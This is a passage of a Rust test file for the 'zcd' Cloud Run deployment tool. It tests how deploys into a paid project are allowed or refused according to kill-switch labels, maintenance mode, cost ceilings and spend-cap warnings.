                name: "ZCD_SECRETS_KEYS".into(),
                value: zcd_core::ports::EnvValue::Literal("API_KEY".into()),
            },
        ]
    );
}

// ---------------------------------------------------------------------------------------------
// An app's paid project and the move to it
// ---------------------------------------------------------------------------------------------

/// `blog` in its own paid project, with `[graduate]` sizing.
const PAID_MANIFEST: &str = "schema = 1\nname = \"blog\"\nrecipe = \"static\"\nproject = \
                             \"zcd-home-4f2a1c\"\nisolated = true\n\n[run]\nport = 80\n\n\
                             [route]\ndomain = \"example.com\"\npath = \"/blog\"\n\n\
                             [graduate]\nceiling = 50\nmin_instances = 2\nmax_instances = 5\n\
                             cpu = 2\nmemory = \"1Gi\"\n";

/// The paid project of `blog`: no kill-switch service, the guard in the old project mirrors the
/// level on the project's labels.
fn paid_project(level: Option<&str>) -> Project {
    let mut pairs = vec![
        ("zcd-host", "isolated"),
        ("zcd-app", "blog"),
        ("zcd-graduate", "blog"),
        ("zcd-region", REGION),
        ("zcd-g2", "passed"),
    ];
    if let Some(level) = level {
        pairs.push((LABEL_KS_LEVEL, level));
    }
    project(&pairs)
}

/// List prices of the paid project in EUR (Cloud Run time, Hosting egress).
fn paid_prices() -> zcd_core::reconcile::graduate::prices::GraduatePrices {
    use zcd_core::reconcile::graduate::prices::{GraduatePrices, PriceItem, PriceKind};
    let items = [
        (PriceKind::RunCpuActive, "s", "0.000021853"),
        (PriceKind::RunMemoryActive, "GiBy.s", "0.000002276"),
        (PriceKind::RunCpuIdle, "s", "0.0000023"),
        (PriceKind::RunMemoryIdle, "GiBy.s", "0.00000025"),
        (PriceKind::HostingEgress, "GiBy", "0.1347"),
    ];
    GraduatePrices::new(
        "EUR",
        zcd_core::ks_state::Timestamp::parse("2026-11-01T09:00:00Z").expect("timestamp"),
        zcd_core::ks_state::Amount::ONE,
        items
            .iter()
            .enumerate()
            .map(|(index, (kind, unit, price))| {
                (
                    format!("0000-0000-{index:04}"),
                    PriceItem {
                        kind: *kind,
                        unit: (*unit).to_owned(),
                        price: price.parse().expect("price"),
                    },
                )
            })
            .collect(),
    )
}

/// The kill-switch state of the paid project: the ceiling `zcd graduate` planned (50 EUR, no
/// fixed costs), with `on_ceiling`.
fn paid_state(on_ceiling: zcd_core::ks_state::OnCeiling) -> KsState {
    let mut state = state(TripLevel::L0);
    state.graduate = Some(zcd_core::ks_state::GraduateState {
        app: "blog".into(),
        ceiling: "50".parse().expect("ceiling"),
        currency: "EUR".into(),
        fixed_monthly: zcd_core::ks_state::Amount::ZERO,
        on_ceiling,
        budget_id: "b1".into(),
        prices_sha256: paid_prices().prices_sha256().expect("sha"),
        ceiling_alert: None,
    });
    state
}

/// The app's service as `zcd graduate` left it: sized by [`PAID_MANIFEST`] (minimum 2 at the
/// service level, maximum 5, 2 vCPU, 1 GiB).
fn size_paid_app(world: &World) {
    let mut template = template_with(old_image(), 0, 5, "zcd-run");
    template.cpu = 2;
    template.memory = "1Gi".into();
    world.run.seed_template(&app_name(), template);
    world.run.simulate_scaling_change(
        &app_name(),
        ServiceScaling {
            min_instances: 2,
            ..ServiceScaling::default()
        },
    );
}

/// A [`World`] for the paid project: the app's service sized by `[graduate]`, no kill-switch
/// service, the ceiling in the state and the prices object next to it.
fn paid_world(level: Option<&str>) -> World {
    let world = World::with_project(paid_project(level));
    block_on(world.run.delete_service(&killswitch_service(&project_id()))).expect("delete");
    size_paid_app(&world);
    world.set_state(&paid_state(zcd_core::ks_state::OnCeiling::Stop));
    world.objects.put(
        &zcd_core::reconcile::graduate::prices::prices_object(NUMBER),
        &paid_prices().to_canonical_bytes().expect("prices"),
    );
    world.run.clear_calls();
    world
}

fn paid_request(caller: Caller) -> DeployRequest {
    DeployRequest {
        manifest: Manifest::from_toml_str(PAID_MANIFEST).expect("paid manifest"),
        trigger: match caller {
            Caller::Human => Trigger::Manual,
            Caller::Ci => Trigger::Push,
        },
        ..request(caller, Trigger::Manual)
    }
}

/// A row of [`labels_decide_the_exit_code`]: mirror level, service labels, exit code.
type Case = (
    Option<&'static str>,
    &'static [(&'static str, &'static str)],
    u8,
);

/// The table of refusals: the kill-switch mirror (20, 21), the moved app (22), maintenance mode
/// (23), or a deploy (0), for a person and for CI, in a zero-cost and in a paid project. The
/// guard wins over the service labels; the move wins over maintenance mode.
#[test]
fn labels_decide_the_exit_code() {
    // (mirror level, service labels, expected exit code; 0 = deployed)
    let cases: [Case; 7] = [
        (Some("0"), &[], 0),
        (Some("50"), &[], EXIT_TRIPPED),
        (None, &[], EXIT_STATE_INVALID),
        (
            Some("0"),
            &[("zcd-graduated-to", "zcd-blog-9b8c7d")],
            EXIT_GRADUATED,
        ),
        (Some("0"), &[("zcd-maintenance", "on")], EXIT_MAINTENANCE),
        (
            Some("0"),
            &[
                ("zcd-graduated-to", "zcd-blog-9b8c7d"),
                ("zcd-maintenance", "on"),
            ],
            EXIT_GRADUATED,
        ),
        (
            Some("100"),
            &[("zcd-graduated-to", "zcd-blog-9b8c7d")],
            EXIT_TRIPPED,
        ),
    ];
    for (level, service_labels, code) in cases {
        for paid in [false, true] {
            for caller in [Caller::Human, Caller::Ci] {
                let world = if paid {
                    paid_world(level)
                } else {
                    let world = World::new();
                    world.run.insert_service(killswitch(level));
                    world
                };
                let mut pairs = vec![("zcd-project", "blog")];
                pairs.extend_from_slice(service_labels);
                world.run.insert_service(app_service(labels(&pairs)));
                make_public(&world.run, &app_name());
                if paid {
                    size_paid_app(&world);
                }
                let request = if paid {
                    paid_request(caller)
                } else {
                    request(caller, Trigger::Manual)
                };
                let case = format!("{level:?} {service_labels:?} paid={paid} {caller:?}");
                match run_deploy(&world, world.ports(), &request, T0) {
                    Ok(DeployOutcome::Deployed(_)) => assert_eq!(code, 0, "{case}"),
                    Ok(other) => panic!("{case}: {other:?}"),
                    Err(err) => {
                        assert_eq!(err.exit_code(), code, "{case}: {err}");
                        assert_eq!(world.mutations(), Vec::<String>::new(), "{case}");
                        assert!(world.builder.calls().is_empty(), "{case}: nothing built");
                    }
                }
            }
        }
    }
}

/// The refusal of a moved app names where it went.
#[test]
fn a_moved_app_is_refused_with_its_new_project() {
    let world = World::new();
    world.run.insert_service(app_service(labels(&[
        ("zcd-project", "blog"),
        ("zcd-graduated-to", "zcd-blog-9b8c7d"),
    ])));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert!(
        matches!(&err, DeployError::Graduated { to_project, .. } if to_project == "zcd-blog-9b8c7d"),
        "{err:?}"
    );
    let text = err.to_string();
    assert!(text.contains("moved to project zcd-blog-9b8c7d"), "{text}");
    assert!(text.contains("Nothing was built or changed"), "{text}");
}

/// Maintenance mode turned on while the deploy ran (found on the re-read before the traffic
/// switch): exit 23, the candidate gets no traffic.
#[test]
fn maintenance_mode_found_mid_deploy_stops_before_the_traffic_switch() {
    struct LabelOnProbe<'a> {
        inner: &'a FakeHttpProbe,
        run: &'a FakeRun,
    }
    #[async_trait]
    impl HttpProbe for LabelOnProbe<'_> {
        async fn get(&self, request: &HttpProbeRequest) -> Result<HttpProbeResponse, PortError> {
            if let Some(mut service) = self.run.service(&app_name()) {
                service.labels.insert("zcd-maintenance".into(), "on".into());
                self.run.insert_service(service);
            }
            self.inner.get(request).await
        }
    }
    let world = World::new();
    let probe = LabelOnProbe {
        inner: &world.probe,
        run: &world.run,
    };
    let err = failed(run_deploy(
        &world,
        world.ports_with(&world.run, &probe),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_MAINTENANCE, "{err}");
    assert_eq!(world.traffic_switches(), 0);
}

/// CI decides from labels only: the mirror on the paid project's labels and the service's
/// labels; no state object, no billing, no budgets.
#[test]
fn ci_in_a_paid_project_reads_only_project_and_service_labels() {
    let world = paid_world(Some("0"));
    world.objects.clear_calls();
    deployed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Ci),
        T0,
    ));
    assert_eq!(world.objects.calls(), Vec::<StateCall>::new());
    assert!(
        world.billing.calls().is_empty(),
        "{:?}",
        world.billing.calls()
    );
    assert!(
        world.budgets.calls().is_empty(),
        "{:?}",
        world.budgets.calls()
    );
    assert!(
        world
            .run
            .calls()
            .contains(&RunCall::GetService(killswitch_service(&project_id()))),
        "a guard inside the paid project mirrors on its own service: read too"
    );
    assert!(
        world
            .projects
            .calls()
            .iter()
            .filter(|call| matches!(call, ProjectsCall::GetProject(_)))
            .count()
            >= 2,
        "the project and its mirror label are read: {:?}",
        world.projects.calls()
    );
}

/// In a paid project the guard mirrors on the project's labels (guard in the old project) or on
/// the project's own kill-switch service (guard inside it): the higher level of the two decides.
#[test]
fn the_higher_mirror_of_a_paid_project_decides() {
    for caller in [Caller::Human, Caller::Ci] {
        let world = paid_world(Some("50"));
        world.run.insert_service(killswitch(Some("0")));
        let err = failed(run_deploy(&world, world.ports(), &paid_request(caller), T0));
        assert_eq!(err.exit_code(), EXIT_TRIPPED, "{caller:?}: {err}");

        let world = paid_world(Some("0"));
        world.run.insert_service(killswitch(Some("100")));
        let err = failed(run_deploy(&world, world.ports(), &paid_request(caller), T0));
        assert_eq!(err.exit_code(), EXIT_TRIPPED, "{caller:?}: {err}");

        // Only the service carries the mirror (guard inside the paid project).
        let world = paid_world(None);
        world.run.insert_service(killswitch(Some("0")));
        deployed(run_deploy(&world, world.ports(), &paid_request(caller), T0));

        let world = paid_world(Some("0"));
        world.run.insert_service(killswitch(Some("0")));
        deployed(run_deploy(&world, world.ports(), &paid_request(caller), T0));
    }
}

/// A deploy in the paid project keeps `[graduate].min_instances` at the service level; the
/// template keeps none and is sized by `[graduate]`.
#[test]
fn a_paid_deploy_keeps_its_minimum_at_the_service_level() {
    for caller in [Caller::Human, Caller::Ci] {
        let world = paid_world(Some("0"));
        let report = deployed(run_deploy(&world, world.ports(), &paid_request(caller), T0));
        let writes: Vec<(RevisionTemplate, ServiceScalingWrite)> = world
            .run
            .calls()
            .into_iter()
            .filter_map(|call| match call {
                RunCall::UpdateTemplate {
                    template, scaling, ..
                } => Some((template, scaling)),
                _ => None,
            })
            .collect();
        let [(template, scaling)] = writes.as_slice() else {
            panic!("{caller:?}: {writes:#?}");
        };
        assert_eq!(*scaling, ServiceScalingWrite::Keep { min: 2 }, "{caller:?}");
        assert_eq!(template.min_instances, 0, "the template keeps no instance");
        assert_eq!(template.max_instances, 5);
        assert_eq!(template.cpu, 2);
        assert_eq!(template.memory, "1Gi");
        let service = world.run.service(&app_name()).expect("service");
        assert_eq!(service.scaling.min_instances, 2, "{caller:?}");
        assert!(
            report.notes.iter().all(|note| !note.contains("spend cap")),
            "{:?}",
            report.notes
        );
    }
}

/// The same zcd.toml deployed to the zero-cost project (before the move switched `project`)
/// keeps the zero-cost sizing: `[run]`, nothing kept.
#[test]
fn graduate_settings_apply_only_in_the_paid_project() {
    let world = World::new();
    let mut request = request(Caller::Human, Trigger::Manual);
    request.manifest =
        Manifest::from_toml_str(&PAID_MANIFEST.replace("isolated = true\n", "")).expect("manifest");
    deployed(run_deploy(&world, world.ports(), &request, T0));
    let scalings: Vec<ServiceScalingWrite> = world
        .run
        .calls()
        .into_iter()
        .filter_map(|call| match call {
            RunCall::UpdateTemplate { scaling, .. } => Some(scaling),
            _ => None,
        })
        .collect();
    assert_eq!(scalings, [ServiceScalingWrite::Reset]);
    let template = &candidate_templates(&world)[0];
    assert_eq!((template.cpu, template.max_instances), (1, 2));
}

/// A paid project wants the app's own zcd.toml with `[graduate]`.
#[test]
fn a_paid_project_refuses_a_manifest_without_graduate() {
    let world = paid_world(Some("0"));
    let mut request = paid_request(Caller::Human);
    request.manifest =
        Manifest::from_toml_str(PAID_MANIFEST.split("\n[graduate]").next().expect("head"))
            .expect("manifest");
    let err = failed(run_deploy(&world, world.ports(), &request, T0));
    assert!(
        matches!(&err, DeployError::Invalid(text) if text.contains("no [graduate] table")),
        "{err:?}"
    );
    assert_eq!(world.mutations(), Vec::<String>::new());
}

/// The new service of a move (`zcd-graduate-private`) is updated, never made public and never
/// requested over HTTP; a missing production service is not created by `zcd deploy`.
#[test]
fn a_private_service_stays_private_and_a_missing_one_is_not_created() {
    for caller in [Caller::Human, Caller::Ci] {
        let world = paid_world(Some("0"));
        world.run.insert_service(app_service(labels(&[
            ("zcd-project", "blog"),
            ("zcd-graduate-private", "true"),
        ])));
        size_paid_app(&world);
        block_on(world.run.remove_iam_binding(
            &app_name(),
            "roles/run.invoker",
            &Principal("allUsers".into()),
        ))
        .expect("private");
        world.run.clear_calls();
        world.probe.clear_calls();
        let report = deployed(run_deploy(&world, world.ports(), &paid_request(caller), T0));
        assert!(
            !world
                .run
                .calls()
                .iter()
                .any(|call| matches!(call, RunCall::AddIamBinding { .. })),
            "{caller:?}: no allUsers"
        );
        assert!(world.probe.calls().is_empty(), "{caller:?}: no GET");
        assert!(
            report
                .notes
                .iter()
                .any(|note| note.contains("stays private until the move's switch stage")),
            "{:?}",
            report.notes
        );
        assert_eq!(world.traffic_switches(), 1);
    }

    let world = paid_world(Some("0"));
    block_on(world.run.delete_service(&app_name())).expect("delete");
    world.run.clear_calls();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0,
    ));
    assert!(
        matches!(&err, DeployError::Invalid(text) if text.contains("`zcd graduate` creates it")),
        "{err:?}"
    );
    assert_eq!(world.mutations(), Vec::<String>::new());
}

/// A person deploying while Google enforces the paid project's spend cap is warned (the deploy
/// goes on); a cap that cannot be read is a note.
#[test]
fn an_enforced_spend_cap_warns_a_person() {
    use zcd_core::ports::{
        BillingAccountId, BillingInfo, BudgetsApi, CLOUD_RUN_SERVICE_ID, Money, SpendCapBudgetSpec,
        SpendCapOutput,
    };
    use zcd_core::reconcile::graduate::create::spend_cap_display_name;

    let account = BillingAccountId("111111-111111-111111".into());
    let mut world = paid_world(Some("0"));
    world.billing = zcd_testkit::FakeBilling::new().with_link(BillingInfo {
        project: project_id(),
        account: Some(account.clone()),
        enabled: true,
    });
    let budget = block_on(world.budgets.create_spend_cap_budget(
        &account,
        &SpendCapBudgetSpec {
            display_name: spend_cap_display_name(&project_id()),
            amount: Money {
                currency_code: "EUR".into(),
                units: 15,
                nanos: 0,
            },
            project: NUMBER,
            service: CLOUD_RUN_SERVICE_ID.into(),
        },
    ))
    .expect("spend cap");
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0,
    ));
    assert!(
        report.notes.iter().all(|note| !note.contains("spend cap")),
        "configured, not enforced: {:?}",
        report.notes
    );

    world
        .budgets
        .simulate_output(&budget.name, SpendCapOutput::Enforced);
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0 + 60,
    ));
    assert!(
        report.notes.iter().any(|note| note
            .starts_with("warning: Google enforces the spend cap of project zcd-home-4f2a1c")),
        "{:?}",
        report.notes
    );

    // CI reads no budgets: no warning there.
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Ci),
        T0 + 120,
    ));
    assert!(
        report.notes.iter().all(|note| !note.contains("spend cap")),
        "{:?}",
        report.notes
    );

    // Unreadable: a note, the deploy goes on.
    world.budgets.fail_next(
        |_| true,
        PortError::PermissionDenied {
            message: "billing.budgets.get".into(),
        },
    );
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0 + 180,
    ));
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("could not read Google's spend cap")),
        "{:?}",
        report.notes
    );
}

/// The real audit rules inside deploys to the paid project: the app's service keeps
/// `[graduate].min_instances` at the service level, runs up to `[graduate].max_instances`, and the
/// guard runs in the old project (no kill-switch service here). None of that stops a deploy, so CI
/// deploys again and again; the same settings on the preview, or in a zero-cost project, still do.
#[test]
fn the_real_audit_rules_let_deploys_into_the_paid_project_through() {
    let world = paid_world(Some("0"));
    let only = AuditOnly::default();
    let mut audit = rules_audit(&world, &only);
    audit.local.manifest = Some(Manifest::from_toml_str(PAID_MANIFEST).expect("paid manifest"));
    let ports = DeployPorts {
        audit: &audit,
        ..world.ports()
    };
    // The first deploy writes the minimum at the service level; the next ones see it there.
    for now in [T0, T0 + 60, T0 + 120] {
        let report = deployed(run_deploy(&world, ports, &paid_request(Caller::Ci), now));
        assert!(
            report
                .notes
                .iter()
                .all(|note| !note.contains("min-instances") && !note.contains("max-instances")),
            "{:?}",
            report.notes
        );
    }
    assert_eq!(world.traffic_switches(), 3);
    let service = world.run.service(&app_name()).expect("service");
    assert_eq!(service.scaling.min_instances, 2);

    // A person's audit of the same project: no error about the app's scaling or a missing kill
    // switch (the guard is elsewhere).
    let findings = block_on(audit.audit(&project_id(), "blog", false)).expect("audited");
    let blocking: Vec<_> = findings
        .iter()
        .filter(|finding| {
            finding.severity == AuditSeverity::Error
                && ["min-instances", "max-instances", "kill-switch"]
                    .contains(&finding.rule.as_str())
        })
        .collect();
    assert!(blocking.is_empty(), "{blocking:#?}");

    // The preview of the paid project keeps no instance: a service-level minimum there stops its
    // deploy like anywhere else.
    let preview = ServiceName {
        service: "blog-preview".into(),
        ..app_name()
    };
    block_on(world.run.create_service(
        &preview,
        &NewService {
            template: template_with(old_image(), 0, 1, "zcd-run-preview"),
            ingress: Ingress::Internal,
            labels: labels(&[("zcd-project", "blog")]),
        },
    ))
    .expect("preview");
    block_on(world.run.update_template(
        &preview,
        &template_with(old_image(), 0, 1, "zcd-run-preview"),
        &[],
        ServiceScalingWrite::Keep { min: 1 },
    ))
    .expect("preview scaling");
    let findings = block_on(audit.audit(&project_id(), "blog-preview", true)).expect("audited");
    assert!(
        findings
            .iter()
            .any(|finding| finding.rule == "min-instances"
                && finding.severity == AuditSeverity::Error
                && finding.message.contains("service blog-preview")),
        "{findings:#?}"
    );

    // The same service-level minimum on the app of a zero-cost project is an error (a deploy
    // there writes it back to none before its audit runs).
    let world = World::new();
    audited_killswitch(&world, Ingress::Internal);
    block_on(world.run.update_template(
        &app_name(),
        &template_with(old_image(), 0, 2, "zcd-run"),
        &[],
        ServiceScalingWrite::Keep { min: 2 },
    ))
    .expect("scaling");
    let only = AuditOnly::default();
    let audit = rules_audit(&world, &only);
    let findings = block_on(audit.audit(&project_id(), "blog", true)).expect("audited");
    assert!(
        findings
            .iter()
            .any(|finding| finding.rule == "min-instances"
                && finding.severity == AuditSeverity::Error
                && finding.message.contains("service blog ")),
        "{findings:#?}"
    );
}

/// zcd.toml of the paid project with ten warm instances: about 127 EUR of idle minimum a month,
/// above the 50 EUR ceiling.
fn oversized_request(caller: Caller) -> DeployRequest {
    let mut request = paid_request(caller);
    request.manifest = Manifest::from_toml_str(
        &PAID_MANIFEST
            .replace("min_instances = 2", "min_instances = 10")
            .replace("max_instances = 5", "max_instances = 10"),
    )
    .expect("manifest");
    request
}

/// A person's deploy checks the sizing it writes against the ceiling the guard enforces, before
/// anything is built: a plan that breaks it is refused with exit 1, and so is a ceiling that
/// cannot be read.
#[test]
fn a_paid_deploy_that_breaks_the_ceiling_is_refused_before_the_build() {
    let world = paid_world(Some("0"));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &oversized_request(Caller::Human),
        T0,
    ));
    assert!(matches!(err, DeployError::Ceiling { .. }), "{err:?}");
    assert_eq!(err.exit_code(), 1);
    let text = err.to_string();
    assert!(text.contains("does not fit the ceiling"), "{text}");
    assert!(text.contains("Nothing was built or changed"), "{text}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.builder.calls().is_empty());

    // Without the prices object (or without the ceiling in the state) nothing can be checked:
    // refused, fail closed.
    let world = paid_world(Some("0"));
    world
        .objects
        .remove(&zcd_core::reconcile::graduate::prices::prices_object(
            NUMBER,
        ));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0,
    ));
    assert!(
        matches!(&err, DeployError::Ceiling { detail, .. } if detail.contains("prices object")),
        "{err:?}"
    );
    // A prices object without the minimum reserve (an older format) cannot be checked either.
    let world = paid_world(Some("0"));
    let mut old = serde_json::to_value(paid_prices()).expect("prices");
    old.as_object_mut().expect("object").remove("reserve_min");
    world.objects.put(
        &zcd_core::reconcile::graduate::prices::prices_object(NUMBER),
        &serde_json::to_vec(&old).expect("bytes"),
    );
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0,
    ));
    assert!(
        matches!(&err, DeployError::Ceiling { detail, .. } if detail.contains("does not parse")),
        "{err:?}"
    );
    let world = paid_world(Some("0"));
    world.set_state(&state(TripLevel::L0));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Human),
        T0,
    ));
    assert!(
        matches!(&err, DeployError::Ceiling { detail, .. } if detail.contains("no ceiling")),
        "{err:?}"
    );
    assert!(world.builder.calls().is_empty());
}

/// CI cannot read the prices or the ceiling: it deploys only the sizing the service already runs.
#[test]
fn ci_deploys_only_the_sizing_the_paid_service_runs() {
    let world = paid_world(Some("0"));
    deployed(run_deploy(
        &world,
        world.ports(),
        &paid_request(Caller::Ci),
        T0,
    ));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &oversized_request(Caller::Ci),
        T0 + 60,
    ));
    assert!(
        matches!(&err, DeployError::Ceiling { detail, .. } if detail.contains("CI cannot read")),
        "{err:?}"
    );
    assert_eq!(err.exit_code(), 1);
    assert!(
        world.billing.calls().is_empty() && world.budgets.calls().is_empty(),
        "CI reads no billing"
    );
}

/// With `on_ceiling = "alert"` nothing is refused: a sizing above the ceiling, and a ceiling the
/// kill switch recorded as reached this month, are warnings of a person's deploy.
#[test]
fn alert_mode_warns_about_the_ceiling_instead_of_refusing() {
    use zcd_core::ks_state::{CeilingAlert, OnCeiling, Timestamp};
    let world = paid_world(Some("0"));
    world.set_state(&paid_state(OnCeiling::Alert));
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &oversized_request(Caller::Human),
        T0,
    ));
    assert!(
        report.notes.iter().any(
            |note| note.starts_with("warning: ceiling 50.00 EUR (alert only")
                && note.contains("above the ceiling")
        ),
        "{:?}",
        report.notes
    );

    // The kill switch recorded the ceiling as reached in this billing month (November 2026,
    // Pacific time): every person's deploy says so; one from last month does not.
    for (interval, warned) in [
        ("2026-11-01T07:00:00Z", true),
        ("2026-10-01T07:00:00Z", false),
    ] {
        let world = paid_world(Some("0"));
        let mut state = paid_state(OnCeiling::Alert);
        state.graduate.as_mut().expect("graduate").ceiling_alert = Some(CeilingAlert {
            interval: Timestamp::parse(interval).expect("interval"),
            cost: "50.1".parse().expect("cost"),
            at: Timestamp::parse("2026-11-06T12:00:00Z").expect("at"),
        });
        world.set_state(&state);
        let report = deployed(run_deploy(
            &world,
            world.ports(),
            &paid_request(Caller::Human),
            T0,
        ));
        let found = report
            .notes
            .iter()
            .any(|note| note.contains("reached its ceiling this month: 50.10 EUR of 50.00 EUR"));
        assert_eq!(found, warned, "{interval}: {:?}", report.notes);
    }
}
